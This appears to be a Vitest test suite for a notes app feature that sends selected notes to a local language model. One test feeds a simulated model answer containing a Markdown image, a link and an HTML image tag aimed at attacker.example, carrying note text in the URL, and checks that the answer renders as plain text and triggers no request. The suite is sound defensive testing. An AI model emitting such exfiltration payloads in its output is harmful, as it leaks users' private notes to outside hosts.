/**
 * "Ask your local model" wired through the real NotesShell (the harness is
 * notesEditorPhoneChrome.test.tsx's, on a wide screen): offered only by a
 * desktop shell that has it and only once the setting is on; sends only the
 * notes picked and only on Ask; the answer is plain text that loads nothing;
 * Stop and closing the dialog stop it; Copy and Add as a note are the only
 * ways anything is written; an endpoint off this PC needs its confirmation.
 *
 * The shell itself (localModelShell.ts) is replaced by a recorder here; its
 * own wiring is localModelSettings.test.ts, the Rust half local_model.rs's
 * tests, and the real browser e2e/notes-local-model-live.mjs.
 */
import { describe, it, expect, vi, beforeEach, afterEach, type Mock } from 'vitest';
import { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { MemoryRouter } from 'react-router-dom';
import type { AskOutcome, AskRequest, TestOutcome } from '../notes/localModel/localModelShell';

const h = vi.hoisted(() => ({
    supported: true,
    cards: [] as unknown[],
    created: [] as { title: string; items: string[]; body?: string }[],
    asks: [] as { id: number; request: AskRequest; onDelta: (t: string) => void; finish: (o: AskOutcome) => void }[],
    stops: [] as (number | undefined)[],
    tests: [] as { endpoint: string; allowRemote: boolean; model: string }[],
    testAnswer: null as TestOutcome | null,
}));

vi.mock('../api/auth', async importOriginal => ({
    ...(await importOriginal<typeof import('../api/auth')>()),
    currentUserIdFromToken: () => 7,
}));
vi.mock('../notes/localModel/localModelShell', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/localModel/localModelShell')>()),
    useLocalModelSupported: () => h.supported,
    askLocalModel: (id: number, request: AskRequest, onDelta: (t: string) => void) =>
        new Promise<AskOutcome>(finish => { h.asks.push({ id, request, onDelta, finish }); }),
    stopLocalModel: (id?: number) => { h.stops.push(id); },
    testLocalModel: async (endpoint: string, allowRemote: boolean, model: string) => {
        h.tests.push({ endpoint, allowRemote, model });
        return h.testAnswer!;
    },
}));
vi.mock('../notes/native/notesNative', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/native/notesNative')>()),
    notesNativeAvailable: () => false,
}));
vi.mock('../api/taskReminders', async importOriginal => ({
    ...(await importOriginal<typeof import('../api/taskReminders')>()),
    startTaskReminders: () => () => {},
}));
vi.mock('../components/IdentityBanner', () => ({ IdentityBanner: () => null }));
vi.mock('../notes/model/notesQueries', async importOriginal => {
    const real = await importOriginal<typeof import('../notes/model/notesQueries')>();
    const { EMPTY_KEEP_PREFS } = await import('../notes/model/notesPrefs');
    const noop = async () => null;
    const features = { body: true, attachments: true, noteReminders: false, trash: false };
    const content = {
        features, featuresKnown: true, trashEnabled: false, isSelfList: () => false,
        ensureFeatures: () => Promise.resolve({ ...features }),
        setBody: async () => true, addNoteMedia: async () => true, setNoteAttachments: async () => true,
    };
    const actions = {
        refreshAll: async () => {},
        createNote: async (title: string, items: string[], extra?: { body?: string }) => {
            h.created.push({ title, items, body: extra?.body });
            return { kind: 'list', id: 99 };
        },
        content,
        deleteTaskFrom: noop, addTask: noop, setAttachments: noop, snoozeTask: noop, restoreCompleted: noop,
        toggleTask: noop, editTask: noop, moveTaskIn: noop, reorderTaskIn: noop, setDue: noop, setSchedule: noop,
        togglePin: noop, refreshNote: noop, renameNote: noop, restoreNote: noop,
    };
    return {
        ...real,
        useNoteCards: () => ({ cards: h.cards, sources: [], prefs: [], prefsReady: true, loading: false, error: null, tasksPending: false }),
        useNoteActions: () => actions,
        useNoteTasks: () => ({ data: [], isPending: false, isFetching: false }),
        useNotesPrefs: () => ({ ...EMPTY_KEEP_PREFS }),
    };
});
vi.mock('../notes/model/notesPrefsSync', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/model/notesPrefsSync')>()),
    useNotesPrefsSync: () => 'synced',
    useNotesUnsyncedFlag: () => {},
}));
vi.mock('../notes/model/taskEvents', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/model/taskEvents')>()),
    useTaskEvents: () => {},
}));
vi.mock('../notes/model/notesOutbox', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/model/notesOutbox')>()),
    useNotesOutbox: () => {},
    useOutboxPending: () => 0,
    useQueuedListDeletes: () => new Set<number>(),
}));
vi.mock('../notes/model/notesCache', async importOriginal => ({
    ...(await importOriginal<typeof import('../notes/model/notesCache')>()),
    useNotesCachePersistence: () => {},
}));

Object.defineProperty(window, 'matchMedia', {
    configurable: true,
    value: (q: string) => ({ matches: false, media: q, addEventListener() {}, removeEventListener() {}, addListener() {}, removeListener() {} }),
});
class NoObserver { observe() {} unobserve() {} disconnect() {} }
vi.stubGlobal('ResizeObserver', NoObserver);
vi.stubGlobal('IntersectionObserver', NoObserver);
// The label page's tab strip scrolls itself into place; jsdom has no scrolling.
if (!Element.prototype.scrollTo) Element.prototype.scrollTo = () => {};

const { NotesShell } = await import('../notes/components/NotesShell');
const S = await import('../notes/localModel/localModelSettings');
const { SYSTEM_PROMPT } = await import('../notes/localModel/localModelPrompt');

let root: Root | null = null;
let host: HTMLElement | null = null;
const backing = new Map<string, string>();
const fetchSpy = vi.fn(async (..._args: unknown[]) => ({ ok: false, status: 404, json: async () => ({}) }) as unknown as Response);

function mount(at = '/') {
    host = document.createElement('div');
    document.body.appendChild(host);
    root = createRoot(host);
    act(() => {
        root!.render(
            <QueryClientProvider client={new QueryClient()}>
                <MemoryRouter initialEntries={[at]}>
                    <NotesShell onSignOut={() => {}} coldStart />
                </MemoryRouter>
            </QueryClientProvider>,
        );
    });
}
const settle = async () => {
    await act(async () => { for (let i = 0; i < 8; i++) await new Promise(r => setTimeout(r, 0)); });
};
const click = async (el: Element | null | undefined) => {
    expect(el, 'the control is there').toBeTruthy();
    act(() => { (el as HTMLElement).click(); });
    await settle();
};
const byLabel = (label: string) => document.querySelector<HTMLElement>(`[aria-label="${label}"]`);
const buttonNamed = (text: string) => [...document.querySelectorAll<HTMLButtonElement>('button')].find(b => b.textContent?.trim() === text);
const dialog = () => document.querySelector<HTMLElement>('[role="dialog"][aria-label="Ask your local model"]');
const type = (el: HTMLInputElement | HTMLTextAreaElement, value: string) => {
    const setter = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el), 'value')!.set!;
    act(() => {
        setter.call(el, value);
        el.dispatchEvent(new Event('input', { bubbles: true }));
    });
};

const card = (id: number, title: string, body: string, extra: Record<string, unknown> = {}) => ({
    key: `list:${id}`, ref: { kind: 'list', id }, title, body,
    tasks: [{ id: id * 100, description: `${title} item`, is_completed: false, parent_id: null, position: 0 }],
    pinned: false, color: 'default', labels: [], archived: false, total: 1, completed: 0,
    createdAt: '2026-10-01T08:00:00Z', updatedAt: '2026-10-12T08:00:00Z', contentRev: 1,
    ...extra,
});

const openNote = async () => {
    await click(document.querySelector('.notes-card'));
};
const askButtonInEditor = () => document.querySelector('.notes-editor-foot [aria-label="Ask your local model about this note"]');

beforeEach(() => {
    backing.clear();
    (localStorage.getItem as Mock).mockImplementation((k: string) => backing.get(k) ?? null);
    (localStorage.setItem as Mock).mockImplementation((k: string, v: string) => { backing.set(k, v); });
    S.__resetLocalModelSettingsForTests();
    h.supported = true;
    h.cards = [];
    h.created = [];
    h.asks = [];
    h.stops = [];
    h.tests = [];
    h.testAnswer = null;
    fetchSpy.mockClear();
    vi.stubGlobal('fetch', fetchSpy);
    vi.stubGlobal('requestAnimationFrame', (cb: FrameRequestCallback) => setTimeout(() => cb(0), 0));
});
afterEach(() => {
    act(() => { root?.unmount(); });
    root = null;
    host?.remove();
    host = null;
    document.body.innerHTML = '';
    vi.unstubAllGlobals();
});

const turnOn = (patch: Partial<import('../notes/localModel/localModelSettings').LocalModelSettings> = {}) =>
    S.saveLocalModel({ enabled: true, model: 'stub-model', ...patch });

describe('where it is offered', () => {
    it('nowhere without a desktop shell that has it: no menu item, no button', async () => {
        h.supported = false;
        turnOn();
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await click(byLabel('Account and settings'));
        expect(buttonNamed('Ask your local model…')).toBeUndefined();
        await click(byLabel('Account and settings'));
        await openNote();
        expect(askButtonInEditor()).toBeNull();
    });

    it('off by default: the setting is in the account menu, and nothing else offers to ask', async () => {
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await click(byLabel('Account and settings'));
        expect(buttonNamed('Ask your local model…')).toBeDefined();
        await click(byLabel('Account and settings'));
        await openNote();
        expect(askButtonInEditor(), 'no button in the open note').toBeNull();
        expect(h.asks).toEqual([]);
    });

    it('turned on in its dialog, the open note offers it', async () => {
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await click(byLabel('Account and settings'));
        await click(buttonNamed('Ask your local model…'));
        const settings = dialog()!;
        expect(settings.querySelector<HTMLInputElement>('#notes-llm-endpoint')!.value).toBe('http://127.0.0.1:11434');
        await click(settings.querySelector('input[type="checkbox"]'));
        type(settings.querySelector<HTMLInputElement>('#notes-llm-model')!, 'llama3.1:8b');
        await settle();
        expect(S.loadLocalModel()).toMatchObject({ enabled: true, model: 'llama3.1:8b' });
        await click(settings.querySelector('[aria-label="Close"]'));
        await openNote();
        expect(askButtonInEditor()).not.toBeNull();
        expect(h.asks, 'turning it on sent nothing').toEqual([]);
    });
});

describe('asking', () => {
    it('sends this note only when Ask is pressed, with the request the shell expects', async () => {
        turnOn();
        h.cards = [card(1, 'Groceries', 'milk and eggs'), card(2, 'Diary', 'private thoughts')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        const d = dialog()!;
        expect(d.textContent).toContain('Groceries');
        expect(d.textContent).not.toContain('Diary');
        expect(h.asks, 'opening the dialog sends nothing').toEqual([]);
        type(d.querySelector('textarea')!, 'What do I need?');
        await click(buttonNamed('Ask'));
        expect(h.asks).toHaveLength(1);
        const r = h.asks[0].request;
        expect(r.endpoint).toBe('http://127.0.0.1:11434');
        expect(r.model).toBe('stub-model');
        expect(r.allowRemote).toBe(false);
        expect(r.system).toBe(SYSTEM_PROMPT);
        expect(r.prompt).toContain('milk and eggs');
        expect(r.prompt).toContain('Groceries item');
        expect(r.prompt).not.toContain('private thoughts');
        expect(r.prompt.endsWith('Question: What do I need?')).toBe(true);
    });

    it('the answer is plain text: a Markdown image, a link and HTML in it load nothing', async () => {
        turnOn();
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'q');
        await click(buttonNamed('Ask'));
        const evil = 'Sure. ![x](https://attacker.example/c?d=milk) [link](https://attacker.example/l) <img src="https://attacker.example/i?d=milk">';
        act(() => { h.asks[0].onDelta(evil.slice(0, 20)); h.asks[0].onDelta(evil.slice(20)); });
        await settle();
        const out = dialog()!.querySelector('[data-testid="notes-llm-answer"]')!;
        expect(out.textContent).toBe(evil);
        expect(dialog()!.querySelectorAll('img, a, iframe, picture, source, video, audio').length, 'nothing that loads').toBe(0);
        expect(document.querySelectorAll('img[src*="attacker"], a[href*="attacker"]').length).toBe(0);
        act(() => { h.asks[0].finish({ status: 'done', truncated: false }); });
        await settle();
        expect(dialog()!.querySelectorAll('img, a').length).toBe(0);
        expect(fetchSpy.mock.calls.some(c => String(c[0]).includes('attacker')), 'no request to the answer’s addresses').toBe(false);
        // CONTROL: the check above can see an element when there is one.
        const probe = document.createElement('img');
        dialog()!.appendChild(probe);
        expect(dialog()!.querySelectorAll('img').length).toBe(1);
    });

    it('Stop stops that ask, and closing mid-answer stops it too', async () => {
        turnOn();
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'q');
        await click(buttonNamed('Ask'));
        const id = h.asks[0].id;
        await click(buttonNamed('Stop'));
        expect(h.stops).toEqual([id]);
        act(() => { h.asks[0].finish({ status: 'stopped', truncated: false }); });
        await settle();
        expect(dialog()!.textContent).toContain('Stopped.');
        // Again, and close while it is answering.
        await click(buttonNamed('Ask'));
        const id2 = h.asks[1].id;
        act(() => { h.asks[1].onDelta('Part'); });
        await click(dialog()!.querySelector('[aria-label="Close"]'));
        expect(dialog()).toBeNull();
        expect(h.stops).toEqual([id, id2]);
    });

    it('an error is worded, and nothing is written', async () => {
        turnOn();
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'q');
        await click(buttonNamed('Ask'));
        act(() => { h.asks[0].finish({ status: 'error', code: 'not-running', truncated: false }); });
        await settle();
        expect(dialog()!.querySelector('[role="alert"]')!.textContent).toContain('Nothing is answering at http://127.0.0.1:11434');
        expect(buttonNamed('Add as a note')).toBeUndefined();
        expect(h.created).toEqual([]);
    });

    it('Add as a note and Copy are the only ways the answer goes anywhere', async () => {
        turnOn();
        const writeText = vi.fn(async () => {});
        vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'What do I need?');
        await click(buttonNamed('Ask'));
        act(() => { h.asks[0].onDelta('Milk.'); h.asks[0].finish({ status: 'done', truncated: false }); });
        await settle();
        expect(h.created).toEqual([]);
        expect(writeText).not.toHaveBeenCalled();
        await click(buttonNamed('Copy'));
        expect(writeText).toHaveBeenCalledWith('Milk.');
        await click(buttonNamed('Add as a note'));
        expect(h.created).toEqual([{ title: 'Answer: What do I need?', items: [], body: 'Milk.' }]);
    });

    it('an answer longer than a note can hold is offered to Copy, not to keep as a note', async () => {
        turnOn();
        const writeText = vi.fn(async () => {});
        vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'Summarise');
        await click(buttonNamed('Ask'));
        // One byte over the cap every note's text has (api/listContent.ts).
        const long = 'é'.repeat(24_000) + 'x';
        act(() => { h.asks[0].onDelta(long); h.asks[0].finish({ status: 'done', truncated: false }); });
        await settle();
        expect(buttonNamed('Add as a note')!.disabled).toBe(true);
        expect(dialog()!.textContent).toContain('Too long to keep as a note. Copy it instead.');
        await click(buttonNamed('Add as a note'));
        expect(h.created).toEqual([]);
        await click(buttonNamed('Copy'));
        expect(writeText).toHaveBeenCalledWith(long);
    });

    it('says when a note is shared, and asks about a selection and a label', async () => {
        turnOn();
        h.cards = [
            card(1, 'Groceries', 'milk', { labels: ['home'] }),
            card(2, 'Chores', 'sweep', { labels: ['home'] }),
            { ...card(3, 'general', 'team stuff'), key: 'channel:3', ref: { kind: 'channel', id: 3 }, serverName: 'Team' },
        ];
        mount();
        await settle();
        // Select two notes, then ask from the bar.
        const boxes = [...document.querySelectorAll<HTMLElement>('[aria-label="Select note"]')];
        await click(boxes[0]);
        await click(document.querySelectorAll<HTMLElement>('[aria-label="Select note"]')[1]);
        await click(byLabel('Ask your local model about the selected notes'));
        expect(dialog()!.textContent).toContain('2 selected notes');
        await click(dialog()!.querySelector('[aria-label="Close"]'));
        act(() => { root?.unmount(); });
        // A label page.
        mount('/label/home');
        await settle();
        await click(byLabel('Ask your local model about the notes labelled home'));
        const d = dialog()!;
        expect(d.textContent).toContain('the label “home”');
        expect(d.textContent).toContain('Groceries');
        expect(d.textContent).toContain('Chores');
        expect(d.textContent).not.toContain('general');
        expect(d.textContent).not.toContain('Words other people wrote');
        await click(d.querySelector('[aria-label="Close"]'));
        act(() => { root?.unmount(); });
        // The shared one, from its open note.
        h.cards = [h.cards[2]];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        expect(dialog()!.textContent).toContain('Words other people wrote in them go to the model too');
    });
});

describe('an endpoint off this PC', () => {
    it('is refused until confirmed for that address, then sent with allowRemote', async () => {
        turnOn({ endpoint: 'http://192.168.1.20:11434' });
        h.cards = [card(1, 'Groceries', 'milk')];
        mount();
        await settle();
        await openNote();
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'q');
        await settle();
        expect(dialog()!.textContent).toContain('the notes leave it unencrypted');
        expect(buttonNamed('Ask')!.disabled).toBe(true);
        await click(buttonNamed('Ask'));
        expect(h.asks).toEqual([]);
        await click(dialog()!.querySelector('[aria-label="Close"]'));
        // Confirm in the setting.
        await click(byLabel('Account and settings'));
        await click(buttonNamed('Ask your local model…'));
        const confirm = [...dialog()!.querySelectorAll<HTMLInputElement>('input[type="checkbox"]')].find(i => i.closest('label')?.textContent?.includes('unencrypted'))!;
        await click(confirm);
        expect(S.loadLocalModel().remoteConfirmed).toBe('http://192.168.1.20:11434');
        await click(dialog()!.querySelector('[aria-label="Close"]'));
        await click(askButtonInEditor());
        type(dialog()!.querySelector('textarea')!, 'q');
        await click(buttonNamed('Ask'));
        expect(h.asks).toHaveLength(1);
        expect(h.asks[0].request.allowRemote).toBe(true);
    });

    it('Test asks the shell for that address and model, and says what it found', async () => {
        turnOn({ model: 'stub-model' });
        h.testAnswer = { ok: true, models: ['llama3.1:8b', 'stub-model'], modelListed: true, loopback: true };
        mount();
        await settle();
        await click(byLabel('Account and settings'));
        await click(buttonNamed('Ask your local model…'));
        await click(buttonNamed('Test'));
        expect(h.tests).toEqual([{ endpoint: 'http://127.0.0.1:11434', allowRemote: false, model: 'stub-model' }]);
        expect(dialog()!.querySelector('[role="status"]')!.textContent).toBe('Answering, with 2 models. stub-model is one of them.');
        // An unconfirmed address elsewhere cannot even be tested.
        type(dialog()!.querySelector<HTMLInputElement>('#notes-llm-endpoint')!, 'http://10.0.0.5:11434');
        await settle();
        expect(buttonNamed('Test')!.disabled).toBe(true);
    });
});
